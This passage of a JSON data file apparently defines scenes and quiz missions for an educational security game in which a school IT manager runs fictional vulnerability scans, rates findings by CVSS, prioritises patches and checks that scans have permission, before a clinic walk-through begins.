     {
      "t": "doc",
      "id": "f4",
      "x": -1.0,
      "z": 1.0,
      "y0": 2.15,
      "label": "Finding 4",
      "hc": "#0369a1",
      "txt": "Finding 4\nDirectory listing is switched on.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "doc",
      "id": "fp",
      "x": 0.8,
      "z": 1.0,
      "y0": 2.15,
      "label": "Odd result: printer",
      "hc": "#64748b",
      "txt": "Odd result\nPrinter: CRITICAL, remote code execution. But the printer has no such service!",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "doc",
      "id": "permit",
      "x": 4.2,
      "z": 1.2,
      "y0": 1.5,
      "label": "Permission letter",
      "hc": "#15803d",
      "icon": "✍️",
      "txt": "PERMISSION LETTER\nThe school allows the tester to scan its systems on the agreed dates.\nSigned: The Principal",
      "w": 1.5,
      "h": 1.9
     },
     {
      "t": "building",
      "id": "neigh",
      "x": 7.8,
      "z": 1.6,
      "label": "Neighbour school",
      "w": 2.2,
      "h": 2.4
     },
     {
      "t": "home",
      "id": "friend",
      "x": 5.6,
      "z": 4.0,
      "label": "Friend's home router"
     },
     {
      "t": "sign",
      "id": "s1",
      "x": -6.8,
      "z": -5.2,
      "y0": 4.4,
      "w": 2.6,
      "h": 0.8,
      "txt0": "Missing patches",
      "label": "Missing patches",
      "c": "#7f1d1d"
     },
     {
      "t": "sign",
      "id": "s2",
      "x": -3.9,
      "z": -5.2,
      "y0": 4.4,
      "w": 2.6,
      "h": 0.8,
      "txt0": "Open ports",
      "label": "Open ports",
      "c": "#7f1d1d"
     },
     {
      "t": "sign",
      "id": "s3",
      "x": -1.0,
      "z": -5.2,
      "y0": 4.4,
      "w": 2.6,
      "h": 0.8,
      "txt0": "Weak passwords",
      "label": "Weak passwords",
      "c": "#7f1d1d"
     },
     {
      "t": "sign",
      "id": "s4",
      "x": 1.9,
      "z": -5.2,
      "y0": 4.4,
      "w": 2.6,
      "h": 0.8,
      "txt0": "Risky settings",
      "label": "Risky settings",
      "c": "#7f1d1d"
     },
     {
      "t": "sign",
      "id": "s5",
      "x": 4.8,
      "z": -5.2,
      "y0": 4.4,
      "w": 2.6,
      "h": 0.8,
      "txt0": "Student exam marks",
      "label": "Student exam marks",
      "c": "#334155"
     },
     {
      "t": "person",
      "id": "me",
      "x": -1.6,
      "z": 3.8,
      "c": "#be185d",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "You · IT manager"
     }
    ],
    "missions": [
     {
      "k": "cmd",
      "t": "Run a network scan to find live hosts",
      "sec": "scan",
      "say": "**Step 1.** Click the **Vulnerability Scanner**. A **Network Scan** first finds which hosts are alive. Type  <b>scan network</b>  and press Enter.",
      "cmds": [
       {
        "accept": [
         "scan network"
        ],
        "out": [
         "Scanning 10.0.0.0/24 ...",
         "#g Hosts alive: 6",
         "#m web-server  student-db  router  ap ..."
        ],
        "fx": [
         {
          "o": "web",
          "do": "badge",
          "v": "alive",
          "c": "#16a34a"
         },
         {
          "o": "db",
          "do": "badge",
          "v": "alive",
          "c": "#16a34a"
         },
         {
          "o": "router",
          "do": "badge",
          "v": "alive",
          "c": "#16a34a"
         },
         {
          "o": "ap",
          "do": "badge",
          "v": "alive",
          "c": "#16a34a"
         }
        ],
        "hint": "Type: scan network"
       }
      ],
      "ok": "✅ A <b>Network Scan</b> finds which hosts are <b>alive</b>. The deeper scan comes next.",
      "q": "Type the command and press <b>Enter</b>.",
      "screen": "scanpc",
      "prompt": "scan>",
      "on": "scanpc"
     },
     {
      "k": "cmd",
      "t": "Run a deep host scan on the web server",
      "sec": "scan",
      "say": "**Step 2.** Now a deeper **Host Scan** of **one** system. Type  <b>scan host web-server</b>.",
      "cmds": [
       {
        "accept": [
         "scan host web-server",
         "scan host web server"
        ],
        "out": [
         "Host scan: web-server",
         "#r CVSS 9.8  old web software",
         "#y Port 23 open",
         "#r Admin password: default",
         "#y Directory listing ON"
        ],
        "fx": [
         {
          "o": "web",
          "do": "glow",
          "v": "#ef4444"
         },
         {
          "o": "web",
          "do": "badge",
          "v": "CVSS 9.8",
          "c": "#dc2626"
         }
        ],
        "hint": "Type: scan host web-server"
       }
      ],
      "ok": "✅ A <b>Host Scan</b> lists the weaknesses of <b>one</b> system. The web server has an old web server with a <b>CVSS score of 9.8</b>.",
      "q": "Type the command and press <b>Enter</b>.",
      "screen": "scanpc",
      "prompt": "scan>",
      "on": "scanpc"
     },
     {
      "k": "sort",
      "t": "Classify the 4 findings by type",
      "sec": "scan",
      "say": "**Step 3.** Click each **finding** and decide its **type**.",
      "buckets": [
       {
        "l": "Missing patch",
        "c": "#7f1d1d"
       },
       {
        "l": "Open port",
        "c": "#0369a1"
       },
       {
        "l": "Weak password",
        "c": "#7c3aed"
       },
       {
        "l": "Risky setting",
        "c": "#b45309"
       }
      ],
      "items": [
       {
        "o": "f1",
        "txt": "Web software is 14 months old — updates missing.",
        "b": 0,
        "why": "Missing patches are known holes."
       },
       {
        "o": "f2",
        "txt": "Port 23 (Telnet) is open to the network.",
        "b": 1,
        "why": "An open port allows connections."
       },
       {
        "o": "f3",
        "txt": "The admin password is still the default one.",
        "b": 2,
        "why": "A default password is a weak credential."
       },
       {
        "o": "f4",
        "txt": "Directory listing is switched on.",
        "b": 3,
        "why": "It is a risky setting."
       }
      ],
      "ok": "✅ Scanners find <b>missing patches, open ports, weak passwords and risky settings</b>."
     },
     {
      "k": "choose",
      "t": "Check a suspicious scanner result by hand",
      "sec": "scan",
      "say": "**Step 4.** The scanner says the **printer** has a serious problem. Click the **odd result**.",
      "q": "The scanner reports a serious flaw on the printer, but it looks strange. What do you do?",
      "opts": [
       "Delete the printer",
       "Trust it without checking",
       "Ignore all scanner results",
       "Check it by hand — it may be a False Positive"
      ],
      "ans": 3,
      "bad": {
       "0": "You would break something that works.",
       "1": "A scanner can report problems that do not exist.",
       "2": "Most results are real; important ones need a human check."
      },
      "ok": "✅ A <b>False Positive</b> is a problem that does not exist. A person checks every important finding.",
      "on": "fp",
      "fx": [
       {
        "o": "fp",
        "do": "badge",
        "v": "False positive",
        "c": "#64748b"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Know what a tester needs before scanning",
      "sec": "scan",
      "say": "**Step 5.** Click the **Permission letter**.",
      "q": "What must a tester have before scanning?",
      "opts": [
       "Permission from the owner",
       "A secret nickname",
       "A faster computer",
       "A friend watching"
      ],
      "ans": 0,
      "bad": {
       "1": "Not required.",
       "2": "Speed does not make it legal."
      },
      "ok": "✅ Scan only <b>with permission</b>. Scanning someone else’s system can be a crime.",
      "on": "permit",
      "fx": [
       {
        "o": "permit",
        "do": "badge",
        "v": "✔ Signed",
        "c": "#16a34a"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say what a Network Scan finds",
      "sec": "scan",
      "say": "**Step 6.** Click the **Router**.",
      "q": "What does a Network Scan find?",
      "opts": [
       "Every password",
       "The weaknesses of one system",
       "The owner’s name",
       "Which hosts are alive"
      ],
      "ans": 3,
      "bad": {
       "0": "A scan does not reveal passwords.",
       "1": "That is a Host Scan."
      },
      "ok": "✅ A <b>Network Scan</b> finds which hosts are alive.",
      "on": "router"
     },
     {
      "k": "choose",
      "t": "Say what a Host Scan lists",
      "sec": "scan",
      "say": "**Step 7.** Click the **Web Server**.",
      "q": "What does a Host Scan list?",
      "opts": [
       "The price of the system",
       "The students’ names",
       "The weaknesses of one system",
       "Which hosts exist"
      ],
      "ans": 2,
      "bad": {
       "0": "Not part of a scan.",
       "3": "That is a Network Scan."
      },
      "ok": "✅ A <b>Host Scan</b> lists the weaknesses of <b>one</b> system.",
      "on": "web"
     },
     {
      "k": "pick",
      "t": "List what a scanner can find",
      "sec": "scan",
      "say": "**Step 8.** Click the **four signs** that name what a vulnerability scanner can find.",
      "on": [
       "s1",
       "s2",
       "s3",
       "s4"
      ],
      "ok": "✅ <b>Missing patches, open ports, weak passwords and risky settings</b>.",
      "no": {
       "s5": "A scanner finds weaknesses, not exam marks."
      }
     },
     {
      "k": "sort",
      "t": "Decide 4 scans: allowed or not allowed",
      "sec": "scan",
      "say": "**Step 9.** Click each **target** and decide: is the scan **allowed** or **not allowed**?",
      "buckets": [
       {
        "l": "Allowed",
        "c": "#16a34a"
       },
       {
        "l": "Not allowed",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "web",
        "txt": "Scan the school web server — the Principal gave written permission.",
        "b": 0,
        "why": "Permission from the owner makes it legal."
       },
       {
        "o": "neigh",
        "txt": "Scan the neighbour school’s server to see how safe it is.",
        "b": 1,
        "why": "You have no permission — it may be a crime."
       },
       {
        "o": "friend",
        "txt": "Scan a friend’s home router for fun.",
        "b": 1,
        "why": "Not yours and no permission."
       },
       {
        "o": "ap",
        "txt": "Scan the school Wi-Fi in the agreed hours with written permission.",
        "b": 0,
        "why": "Permission, scope and hours are agreed."
       }
      ],
      "ok": "✅ <b>Scans must only be run with permission.</b>"
     }
    ],
    "links": [
     {
      "id": "l1",
      "a": "router",
      "b": "web",
      "c": "#38bdf8",
      "arc": 0.8,
      "pk": 2
     },
     {
      "id": "l2",
      "a": "router",
      "b": "db",
      "c": "#38bdf8",
      "arc": 1.2,
      "pk": 2
     }
    ]
   },
   "cvssRisk": {
    "title": "Risk Rating with CVSS",
    "q": "How serious is each weakness?",
    "guide": "assessId",
    "icon": "📊",
    "tag": "GREENFIELD ACADEMY · RISK BOARD",
    "h3": "Greenfield Academy — risk board",
    "story": "The scan results are in. The IT manager rates every weakness with **CVSS** (0–10) and thinks about **likelihood** and **impact**.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f2f4a",
     "pat": "grid",
     "night": true,
     "accent": "#22c55e"
    },
    "props": [
     {
      "t": "monitor",
      "id": "f1",
      "x": -5.4,
      "z": -6.5,
      "wall": true,
      "y0": 3.5,
      "w": 1.9,
      "label": "Finding 1",
      "txt": [
       "#r CVSS 9.8",
       "Old web server",
       "internet-facing"
      ],
      "stitle": "FINDING 1",
      "theme": {
       "bg": "#0b1220",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "monitor",
      "id": "f2",
      "x": -1.8,
      "z": -6.5,
      "wall": true,
      "y0": 3.5,
      "w": 1.9,
      "label": "Finding 2",
      "txt": [
       "#y CVSS 7.5",
       "Student DB:",
       "weak password"
      ],
      "stitle": "FINDING 2",
      "theme": {
       "bg": "#0b1220",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "monitor",
      "id": "f3",
      "x": 1.8,
      "z": -6.5,
      "wall": true,
      "y0": 3.5,
      "w": 1.9,
      "label": "Finding 3",
      "txt": [
       "#y CVSS 5.3",
       "Port 8080 open",
       "on the printer"
      ],
      "stitle": "FINDING 3",
      "theme": {
       "bg": "#0b1220",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "monitor",
      "id": "f4",
      "x": 5.4,
      "z": -6.5,
      "wall": true,
      "y0": 3.5,
      "w": 1.9,
      "label": "Finding 4",
      "txt": [
       "#g CVSS 2.1",
       "Server version",
       "shown on error page"
      ],
      "stitle": "FINDING 4",
      "theme": {
       "bg": "#0b1220",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "monitor",
      "id": "f5",
      "x": -5.4,
      "z": -6.5,
      "wall": true,
      "y0": 2.1,
      "w": 1.9,
      "label": "Finding 5",
      "txt": [
       "#r CVSS 9.1",
       "Default admin",
       "password"
      ],
      "stitle": "FINDING 5",
      "theme": {
       "bg": "#0b1220",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "monitor",
      "id": "f6",
      "x": -1.8,
      "z": -6.5,
      "wall": true,
      "y0": 2.1,
      "w": 1.9,
      "label": "Finding 6",
      "txt": [
       "#y CVSS 6.5",
       "Directory listing",
       "is on"
      ],
      "stitle": "FINDING 6",
      "theme": {
       "bg": "#0b1220",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "monitor",
      "id": "f7",
      "x": 1.8,
      "z": -6.5,
      "wall": true,
      "y0": 2.1,
      "w": 1.9,
      "label": "Finding 7",
      "txt": [
       "#y CVSS 8.2",
       "Missing patch on",
       "a staff laptop"
      ],
      "stitle": "FINDING 7",
      "theme": {
       "bg": "#0b1220",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "monitor",
      "id": "f8",
      "x": 5.4,
      "z": -6.5,
      "wall": true,
      "y0": 2.1,
      "w": 1.9,
      "label": "Finding 8",
      "txt": [
       "#g CVSS 3.4",
       "Old smart board",
       "(isolated network)"
      ],
      "stitle": "FINDING 8",
      "theme": {
       "bg": "#0b1220",
       "bar": "#7f1d1d"
      }
     },
     {
      "t": "server",
      "id": "web",
      "x": -3.8,
      "z": -1.2,
      "label": "Public web server · CVSS 9.8",
      "ls": 0.95
     },
     {
      "t": "pc",
      "id": "lab",
      "x": 0.2,
      "z": -1.2,
      "label": "Old lab PC · CVSS 9.8 · offline room",
      "ls": 0.95,
      "txt": [
       "#r CVSS 9.8",
       "Not on the network",
       "no student data"
      ],
      "stitle": "LAB PC",
      "mw": 1.4
     },
     {
      "t": "board",
      "id": "impact",
      "x": 4.6,
      "z": -1.2,
      "label": "Impact board",
      "w": 3.2,
      "h": 1.7,
      "txt": [
       "#b RISK =",
       "Likelihood x Impact"
      ],
      "stitle": "RISK"
     },
     {
      "t": "box",
      "id": "bLow",
      "x": -5.2,
      "z": 2.9,
      "w": 2.9,
      "h": 0.8,
      "d": 1.2,
      "c": "#16a34a",
      "label": "Low 0.1 – 3.9"
     },
     {
      "t": "box",
      "id": "bMed",
      "x": -1.7,
      "z": 2.9,
      "w": 2.9,
      "h": 0.8,
      "d": 1.2,
      "c": "#d97706",
      "label": "Medium 4.0 – 6.9"
     },
     {
      "t": "box",
      "id": "bHigh",
      "x": 1.8,
      "z": 2.9,
      "w": 2.9,
      "h": 0.8,
      "d": 1.2,
      "c": "#ea580c",
      "label": "High 7.0 – 8.9"
     },
     {
      "t": "box",
      "id": "bCrit",
      "x": 5.3,
      "z": 2.9,
      "w": 2.9,
      "h": 0.8,
      "d": 1.2,
      "c": "#dc2626",
      "label": "Critical 9.0 – 10.0"
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Read one CVSS score: 9.8",
      "sec": "cvss",
      "say": "**Step 1.** Click **Finding 1** on the wall. It shows a CVSS score of **9.8**.",
      "q": "In which range is a CVSS score of 9.8?",
      "opts": [
       "Low (0.1 – 3.9)",
       "Medium (4.0 – 6.9)",
       "Critical (9.0 – 10.0)",
       "High (7.0 – 8.9)"
      ],
      "ans": 2,
      "bad": {
       "0": "Low scores are under 4.",
       "1": "9.8 is far above 6.9.",
       "3": "High ends at 8.9. 9.8 is above that."
      },
      "ok": "✅ <b>9.8</b> is <b>Critical</b> (9.0 – 10.0) — the first item on the list.",
      "on": "f1",
      "fx": [
       {
        "o": "f1",
        "do": "badge",
        "v": "CRITICAL",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "sort",
      "t": "Sort 8 findings into Low, Medium, High or Critical",
      "sec": "cvss",
      "say": "**Step 2.** Click each **finding** on the wall and put it in the right **CVSS band**.",
      "buckets": [
       {
        "l": "Low",
        "c": "#16a34a"
       },
       {
        "l": "Medium",
        "c": "#d97706"
       },
       {
        "l": "High",
        "c": "#ea580c"
       },
       {
        "l": "Critical",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "f1",
        "txt": "Finding 1 · CVSS 9.8",
        "b": 3,
        "why": "9.0 – 10.0 is Critical."
       },
       {
        "o": "f2",
        "txt": "Finding 2 · CVSS 7.5",
        "b": 2,
        "why": "7.0 – 8.9 is High."
       },
       {
        "o": "f3",
        "txt": "Finding 3 · CVSS 5.3",
        "b": 1,
        "why": "4.0 – 6.9 is Medium."
       },
       {
        "o": "f4",
        "txt": "Finding 4 · CVSS 2.1",
        "b": 0,
        "why": "0.1 – 3.9 is Low."
       },
       {
        "o": "f5",
        "txt": "Finding 5 · CVSS 9.1",
        "b": 3,
        "why": "9.1 is Critical."
       },
       {
        "o": "f6",
        "txt": "Finding 6 · CVSS 6.5",
        "b": 1,
        "why": "6.5 is Medium."
       },
       {
        "o": "f7",
        "txt": "Finding 7 · CVSS 8.2",
        "b": 2,
        "why": "8.2 is High."
       },
       {
        "o": "f8",
        "txt": "Finding 8 · CVSS 3.4",
        "b": 0,
        "why": "3.4 is Low."
       }
      ],
      "ok": "✅ Low 0.1–3.9 · Medium 4.0–6.9 · High 7.0–8.9 · Critical 9.0–10.0.",
      "hint": "Low 0.1–3.9, Medium 4.0–6.9, High 7.0–8.9, Critical 9.0–10.0."
     },
     {
      "k": "pick",
      "t": "Choose which of two equal scores is fixed first",
      "sec": "prio",
      "say": "**Step 3.** Two systems both have **CVSS 9.8**. Click the one you **fix first**: think about **likelihood and impact**.",
      "on": "web",
      "ok": "✅ The <b>public web server</b> is reachable from the internet and holds student data: <b>higher likelihood and impact</b>.",
      "no": {
       "lab": "The old lab PC is offline and holds no student data — lower likelihood and impact. Fix the public web server first."
      },
      "fx": [
       {
        "o": "web",
        "do": "badge",
        "v": "FIX FIRST",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "form",
      "t": "Work out the risk of the public web server",
      "sec": "cvss",
      "say": "**Step 4.** Click the **public web server**. Rate its **likelihood** and **impact**, then its **risk**.",
      "fields": [
       {
        "id": "l",
        "l": "Likelihood (how easy to attack)",
        "opts": [
         "Medium",
         "Low",
         "High — on the internet"
        ],
        "ans": 2,
        "hint": "It faces the internet, so it is easy to reach."
       },
       {
        "id": "i",
        "l": "Impact (how much harm)",
        "opts": [
         "High — holds student data",
         "Medium",
         "Low"
        ],
        "ans": 0,
        "hint": "It holds student data."
       },
       {
        "id": "r",
        "l": "Risk level",
        "opts": [
         "Medium",
         "Critical",
         "Low"
        ],
        "ans": 1,
        "hint": "High likelihood and high impact make the risk Critical."
       }
      ],
      "ok": "✅ <b>High likelihood × high impact = Critical risk.</b>",
      "on": "web",
      "fx": [
       {
        "o": "web",
        "do": "glow",
        "v": "#ef4444"
       },
       {
        "o": "web",
        "do": "badge",
        "v": "RISK: CRITICAL",
        "c": "#dc2626"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Say the range of a CVSS score",
      "sec": "cvss",
      "say": "**Step 5.** Click the **Impact board**.",
      "q": "What is the range of a CVSS score?",
      "opts": [
       "A to Z",
       "Red, blue or green",
       "1 to 100",
       "0 to 10"
      ],
      "ans": 3,
      "bad": {
       "0": "Scores are numbers.",
       "2": "CVSS uses 0 to 10."
      },
      "ok": "✅ CVSS gives every weakness a score from <b>0 to 10</b>.",
      "on": "impact"
     },
     {
      "k": "pick",
      "t": "Rate a score of 5.3",
      "sec": "cvss",
      "say": "**Step 6.** Finding 3 has a score of **5.3**. Click its **band** on the floor.",
      "on": "bMed",
      "ok": "✅ <b>5.3</b> is <b>Medium</b> (4.0 – 6.9).",
      "no": {
       "bLow": "Low ends at 3.9.",
       "bHigh": "High starts at 7.0.",
       "bCrit": "Critical starts at 9.0."
      }
     },
     {
      "k": "choose",
      "t": "Say what Impact means",
      "sec": "cvss",
      "say": "**Step 7.** Click the **Impact board**.",
      "q": "What does “Impact” mean in risk?",
      "opts": [
       "How old the device is",
       "How big the device is",
       "How easy it is to attack",
       "How much harm it causes"
      ],
      "ans": 3,
      "bad": {
       "0": "Age is not Impact.",
       "2": "That is Likelihood."
      },
      "ok": "✅ <b>Likelihood</b> = how easy to attack. <b>Impact</b> = how much harm.",
      "on": "impact"
     },
     {
      "k": "seq",
      "t": "Rate 3 scores",
      "sec": "cvss",
      "say": "**Step 8.** Rate three scores. Click the band for **2.1**, then **7.5**, then **9.4**.",
      "on": [
       "bLow",
       "bHigh",
       "bCrit"
      ],
      "ok": "✅ 2.1 is <b>Low</b>, 7.5 is <b>High</b>, 9.4 is <b>Critical</b>.",
      "steps": [
       "2.1 = Low",
       "7.5 = High",
       "9.4 = Critical"
      ]
     }
    ]
   },
   "patchQueue": {
    "title": "Prioritise & Patch",
    "q": "What do we fix first, and did it work?",
    "guide": "assessId",
    "icon": "🩹",
    "tag": "GREENFIELD ACADEMY · PATCH QUEUE",
    "h3": "Greenfield Academy — patch queue",
    "story": "The IT manager now decides **what to fix first**, **patches** the web server, and **scans again** to prove it worked.",
    "env": {
     "floor": "#1e293b",
     "wall": "#1f2f4a",
     "pat": "grid",
     "night": true,
     "accent": "#22c55e"
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8.5,
      "h": 0.95,
      "txt0": "GREENFIELD ACADEMY · PATCH QUEUE",
      "nolabel": true
     },
     {
      "t": "monitor",
      "id": "w1",
      "x": -5.4,
      "z": -6.5,
      "wall": true,
      "y0": 2.6,
      "w": 2.2,
      "label": "Weakness A",
      "txt": [
       "#r CRITICAL",
       "Web server",
       "on the internet"
      ],
      "stitle": "A"
     },
     {
      "t": "monitor",
      "id": "w2",
      "x": -2.4,
      "z": -6.5,
      "wall": true,
      "y0": 2.6,
      "w": 2.2,
      "label": "Weakness B",
      "txt": [
       "#y HIGH",
       "Student database",
       "weak password"
      ],
      "stitle": "B"
     },
     {
      "t": "monitor",
      "id": "w3",
      "x": 0.6,
      "z": -6.5,
      "wall": true,
      "y0": 2.6,
      "w": 2.2,
      "label": "Weakness C",
      "txt": [
       "#y MEDIUM",
       "Printer",
       "port open"
      ],
      "stitle": "C"
     },
     {
      "t": "monitor",
      "id": "w4",
      "x": 3.6,
      "z": -6.5,
      "wall": true,
      "y0": 2.6,
      "w": 2.2,
      "label": "Weakness D",
      "txt": [
       "#g LOW",
       "Error page shows",
       "version number"
      ],
      "stitle": "D"
     },
     {
      "t": "server",
      "id": "web",
      "x": -4.4,
      "z": -2.4,
      "label": "Web Server",
      "s": 1.1
     },
     {
      "t": "box",
      "id": "patch",
      "x": -1.4,
      "z": -1.8,
      "w": 1.5,
      "h": 0.55,
      "d": 1.0,
      "c": "#2563eb",
      "label": "Security patch"
     },
     {
      "t": "pc",
      "id": "scanpc",
      "x": 1.6,
      "z": -2.6,
      "label": "Vulnerability Scanner",
      "txt": [
       "#g Scanner ready",
       "#m scan host web-server"
      ],
      "stitle": "SCANNER",
      "theme": {
       "bg": "#020617",
       "bar": "#14532d"
      }
     },
     {
      "t": "pc",
      "id": "old",
      "x": 5.4,
      "z": -2.2,
      "label": "Old lab PC (cannot be patched)",
      "txt": [
       "#r Old system",
       "#y No patch exists"
      ],
      "stitle": "OLD PC",
      "mw": 1.4
     },
     {
      "t": "board",
      "id": "qboard",
      "x": -5.0,
      "z": 2.4,
      "label": "Fixing order",
      "w": 3.2,
      "h": 1.7,
      "txt": [
       "#b FIX FIRST:",
       "Critical + internet",
       "then High + sensitive"
      ],
      "stitle": "QUEUE"
     },
     {
      "t": "monitor",
      "id": "easy",
      "x": 2.2,
      "z": 1.6,
      "w": 2.4,
      "label": "Intern's plan: smart board first",
      "txt": [
       "#y Intern plan:",
       "1. Smart board (Low)",
       "2. Error page (Low)",
       "3. Web server…"
      ],
      "stitle": "PLAN",
      "theme": {
       "bg": "#1c1917",
       "bar": "#92400e"
      }
     },
     {
      "t": "person",
      "id": "me",
      "x": -1.6,
      "z": 3.2,
      "c": "#be185d",
      "style": "hijab",
      "hc": "#7c3aed",
      "label": "You · IT manager"
     },
     {
      "t": "plant",
      "id": "pl",
      "x": 8.0,
      "z": 2.6
     }
    ],
    "missions": [
     {
      "k": "seq",
      "t": "Put the 4 weaknesses in fixing order",
      "sec": "prio",
      "say": "**Step 1.** Click the four weaknesses in the order you **fix** them: **Critical on an internet-facing system** first, then **High** on sensitive data, then **Medium**, then **Low**.",
      "on": [
       "w1",
       "w2",
       "w3",
       "w4"
      ],
      "ok": "✅ <b>Critical on the internet</b> → High with sensitive data → Medium → Low.",
      "steps": [
       "Critical + internet-facing",
       "High + student data",
       "Medium",
       "Low"
      ]
     },
     {
      "k": "drag",
      "t": "Patch the web server",
      "sec": "prio",
      "say": "**Step 2.** Press the **Security patch**, hold, and drag it onto the **Web Server**.",
      "ok": "✅ The web server is <b>patched</b>. The weakness should be gone — but we must check.",
      "fx": [
       {
        "o": "web",
        "do": "badge",
        "v": "✔ Patched",
        "c": "#2563eb"
       },
       {
        "o": "web",
        "do": "pulse",
        "v": 1500
       },
       {
        "o": "patch",
        "do": "hide"
       }
      ],
      "nope": "Drop the patch on the <b>Web Server</b>.",
      "from": "patch",
      "to": "web"
     },
     {
      "k": "cmd",
      "t": "Scan the web server again to check the fix",
      "sec": "prio",
      "say": "**Step 3.** Click the **Vulnerability Scanner**. Run it again on the same server: type  <b>scan host web-server</b>.",
      "cmds": [
       {
        "accept": [
         "scan host web-server",
         "scan host web server"
        ],
        "out": [
         "Host scan: web-server",
         "#g CVSS 9.8 finding: GONE",
         "#g No critical findings"
        ],
        "fx": [
         {
          "o": "web",
          "do": "badge",
          "v": "✔ Re-scan clean",
          "c": "#16a34a"
         },
         {
          "o": "web",
          "do": "glow"
         }
        ],
        "hint": "Type: scan host web-server"
       }
      ],
      "ok": "✅ The <b>re-scan</b> proves the patch worked. Without it nobody knows.",
      "q": "Type the command and press <b>Enter</b>.",
      "screen": "scanpc",
      "prompt": "scan>",
      "on": "scanpc"
     },
     {
      "k": "choose",
      "t": "Handle a weakness that cannot be fixed yet",
      "sec": "prio",
      "say": "**Step 4.** The **old lab PC** cannot be patched yet. Click it.",
      "q": "What do you do with a weakness you cannot fix yet?",
      "opts": [
       "Hope nobody finds it",
       "Record it, give it an owner, and review it on a set date",
       "Delete the report",
       "Forget it"
      ],
      "ans": 1,
      "bad": {
       "2": "That hides the problem.",
       "3": "An unrecorded risk is a hidden risk."
      },
      "ok": "✅ <b>Risk Acceptance</b>: record it, give it an <b>owner</b>, and <b>review</b> it on a set date.",
      "on": "old",
      "fx": [
       {
        "o": "old",
        "do": "badge",
        "v": "Risk accepted · review in 30 days",
        "c": "#d97706"
       }
      ]
     },
     {
      "k": "choose",
      "t": "Choose what is fixed first",
      "sec": "prio",
      "say": "**Step 5.** Click the **Fixing order** board.",
      "q": "What is fixed first?",
      "opts": [
       "The oldest devices",
       "The easiest ones",
       "Critical weaknesses on internet-facing systems",
       "The smart board"
      ],
      "ans": 2,
      "bad": {
       "0": "Age alone is not the priority.",
       "1": "Easy items first can leave the riskiest hole open."
      },
      "ok": "✅ <b>Critical weaknesses on internet-facing systems</b> are fixed first.",
      "on": "qboard"
     },
     {
      "k": "choose",
      "t": "Say what comes after Critical",
      "sec": "prio",
      "say": "**Step 6.** Click **Weakness B**.",
      "q": "What comes right after Critical in the order?",
      "opts": [
       "High weaknesses on systems with sensitive data",
       "The smart board",
       "Nothing — stop after Critical",
       "Low weaknesses"
      ],
      "ans": 0,
      "bad": {
       "2": "The list continues down.",
       "3": "Medium comes before Low."
      },
      "ok": "✅ After Critical: <b>High on sensitive data</b>, then Medium, then Low.",
      "on": "w2"
     },
     {
      "k": "choose",
      "t": "Say why we scan again",
      "sec": "prio",
      "say": "**Step 7.** Click the **Vulnerability Scanner**.",
      "q": "Why do we scan again after a fix?",
      "opts": [
       "To make the scan longer",
       "To find new students",
       "To confirm the weakness is gone",
       "Because the first scan was boring"
      ],
      "ans": 2,
      "bad": {
       "0": "The aim is proof.",
       "1": "A scan is about weaknesses."
      },
      "ok": "✅ <b>Patch and re-scan</b>: the second scan confirms that the weakness is gone.",
      "on": "scanpc"
     },
     {
      "k": "pick",
      "t": "Spot the mistake: easy items first",
      "sec": "mist",
      "say": "**Step 8.** The intern wrote a plan. Click the plan that makes **the mistake**.",
      "on": "easy",
      "ok": "✅ <b>Easy items first</b> leaves the riskiest hole open. Fix by risk, not by effort.",
      "no": {
       "w1": "Fixing the critical web server first is correct.",
       "qboard": "That board shows the right order."
      },
      "fx": [
       {
        "o": "easy",
        "do": "badge",
        "v": "✖ Wrong order",
        "c": "#dc2626"
       }
      ]
     }
    ]
   },
   "vulnTypes": {
    "title": "Spot the Vulnerabilities",
    "q": "Where can a system be weak?",
    "guide": "vulnSys",
    "icon": "🏥",
    "tag": "AL NOOR CLINIC · WEAK SPOTS",
    "h3": "Al Noor Clinic — walk-through",
    "story": "You walk through **Al Noor Clinic**. It uses an **infusion pump with a 2009 operating system**, a **server not updated for 400 days**, and **Wi-Fi with no password**. Find every weak spot.",
    "env": {
     "floor": "#e6ecef",
     "wall": "#d8e6ec",
     "pat": "tile",
     "accent": "#0f766e",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 8,
      "h": 0.95,
      "txt0": "AL NOOR CLINIC",
      "nolabel": true
     },
     {
      "t": "bed",
      "id": "bed",
      "x": -5.6,
      "z": -3.4,
      "label": "Patient bed"
     },
     {
      "t": "pump",
      "id": "pump",
      "x": -3.6,
      "z": -3.0,
      "label": "Infusion pump · 2009 OS",
      "txt": [
       "#y OS: 2009",
       "#r No updates",
       "#r Cannot upgrade"
      ]
     },
     {
      "t": "server",
      "id": "srv",
      "x": -0.6,
      "z": -3.6,
      "label": "Server · not updated for 400 days",
      "ls": 0.9
     },
     {
      "t": "wifi",
      "id": "wifi",
      "x": 2.6,
      "z": -3.6,
      "label": "Clinic Wi-Fi · no password",
      "s": 0.9,
      "ls": 0.9
     },
     {
      "t": "pc",
      "id": "recep",
      "x": 5.8,
      "z": -2.8,
      "label": "Reception PC",
      "txt": [
       "#b RECEPTION",
       "#w Password: clinic123",
       "#r on a sticky note"
      ],
      "stitle": "RECEPTION",
      "mw": 1.5
     },
     {
      "t": "box",
      "id": "sticky",
      "x": 5.0,
      "z": -1.8,
      "w": 0.5,
      "h": 0.05,
      "d": 0.5,
      "c": "#facc15",
      "label": "Password on a sticky note",
      "y": 0.9,
      "ls": 0.8,
      "nolabel": false
     },
     {
      "t": "laptop",
